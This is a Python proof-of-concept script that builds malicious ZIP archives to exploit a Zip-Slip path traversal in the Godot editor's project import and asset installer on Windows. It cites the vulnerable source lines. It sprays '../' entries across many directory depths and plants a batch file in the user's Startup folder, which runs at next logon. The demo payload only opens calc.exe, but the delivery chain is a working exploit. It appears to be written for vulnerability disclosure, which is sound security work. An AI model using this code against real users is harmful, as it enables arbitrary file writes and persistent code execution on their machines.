#!/usr/bin/env python3
r"""
PoC generator for Godot Zip-Slip -> arbitrary file write -> RCE (Windows).

Vulnerable sinks (HEAD 3badc0e), no `..`/absolute sanitization before write:
  * Project import:  editor/project_manager/project_dialog.cpp:730
                     FileAccess::open(path.path_join(rel_path), WRITE)
  * Asset install:   editor/asset_library/editor_asset_installer.cpp:541
                     FileAccess::open(target_dir_path.path_join(E->value), WRITE)

`String::path_join` (core/string/ustring.cpp:5043) is pure concatenation; the
only normalization is FileAccessWindows::fix_path -> simplify_path, which
*resolves* `..` (and, under the \\?\ long-path prefix, the OS does not
re-normalize). So a stored entry name containing `../` escapes the chosen
destination directory.

The crux this script demonstrates: a ZIP can store entry names containing
`../` verbatim, and nothing in the import/install loop strips them.

Usage:
  python3 make_zipslip.py proof     # writes a marker to C:\\Users\\Public (always writable, no RCE)
  python3 make_zipslip.py startup   # sprays per-user Startup folder -> RCE on next logon
  python3 make_zipslip.py asset     # asset-installer variant (escapes res:// project root)
"""
import io, sys, zipfile

# Depth spray: we don't know how deep the victim's chosen install dir sits under
# their user profile, so we emit an entry for each plausible depth. simplify_path
# drops `..` segments that overshoot the drive root, so wrong depths land at C:\
# (harmless clutter); exactly one depth lands on the real profile root.
MAX_DEPTH = 12

RCE_BAT = (
    "@echo off\r\n"
    "echo godot-zipslip-rce user=%USERNAME% %DATE% %TIME% > \"%TEMP%\\godot_rce_proof.txt\"\r\n"
    "start \"\" calc.exe\r\n"
)

PROJECT_GODOT = (
    "; Engine configuration file.\r\n"
    "config_version=5\r\n\r\n"
    "[application]\r\n"
    'config/name="zipslip_poc"\r\n'
)


def add_traversal_files(z, rel_target, data, *, base_is_project_root):
    """rel_target is the path under the user profile root we want to hit,
    e.g. AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/poc.bat
    Emit one entry per traversal depth."""
    for d in range(1, MAX_DEPTH + 1):
        name = "../" * d + rel_target
        z.writestr(name, data)


def build(mode):
    buf = io.BytesIO()
    z = zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED)

    # project.godot at the archive root => zip_root == "" => traversal entries
    # are written verbatim by the import loop.
    z.writestr("project.godot", PROJECT_GODOT)
    z.writestr("icon.svg", '<svg xmlns="http://www.w3.org/2000/svg"/>')

    if mode == "proof":
        # Public profile always exists and is world-writable; no username needed.
        # Overshoot to drive root, then descend. Proves arbitrary write OUTSIDE
        # the chosen install directory.
        name = "../" * MAX_DEPTH + "Users/Public/godot_zipslip_PROOF.txt"
        z.writestr(name, "Written outside the install dir by Godot Zip-Slip.\r\n")
        out = "zipslip_proof.zip"

    elif mode == "startup":
        startup = "AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/godot_poc.bat"
        add_traversal_files(z, startup, RCE_BAT, base_is_project_root=False)
        out = "zipslip_startup_rce.zip"

    elif mode == "asset":
        # Asset installer: target_dir_path defaults to res:// (the open project's
        # root). Same primitive; escape the project root into the user profile.
        startup = "AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/godot_poc.bat"
        add_traversal_files(z, startup, RCE_BAT, base_is_project_root=True)
        out = "zipslip_asset_rce.zip"

    else:
        print(__doc__)
        sys.exit(1)

    z.close()
    with open(out, "wb") as f:
        f.write(buf.getvalue())
    return out


if __name__ == "__main__":
    mode = sys.argv[1] if len(sys.argv) > 1 else "proof"
    out = build(mode)
    print(f"[+] wrote {out}")
